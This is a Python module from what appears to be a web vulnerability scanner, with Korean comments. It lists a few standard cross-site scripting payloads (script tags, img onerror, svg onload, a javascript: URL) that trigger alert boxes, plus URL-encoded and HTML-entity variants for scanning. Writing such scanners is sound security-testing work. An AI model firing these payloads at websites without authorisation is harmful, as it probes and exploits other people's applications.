# xss/xss_payloads.py

import urllib.parse

class XSSPayloads:
    def __init__(self):
        # 핵심 페이로드만 사용 (속도 향상)
        self.payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert(1)>",
            "'\"><script>alert(1)</script>",
            "<svg/onload=alert(1)>",
            "javascript:alert(1)",
        ]
        
        # 빠른 스캔용 (기본 페이로드만)
        self.quick_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
        ]

    def get_all(self):
        """기본 + URL 인코딩 + HTML 엔티티 버전까지 포함"""
        encoded = [urllib.parse.quote(p) for p in self.payloads]
        html_entities = [p.replace("<", "&lt;").replace(">", "&gt;") for p in self.payloads]

        return self.payloads + encoded + html_entities
    
    def get_quick(self):
        """빠른 스캔용 페이로드 (핵심만)"""
        return self.quick_payloads

# 인스턴스 생성 및 export
_xss_payloads = XSSPayloads()
XSS_PAYLOADS = _xss_payloads.get_all()
XSS_QUICK_PAYLOADS = _xss_payloads.get_quick()




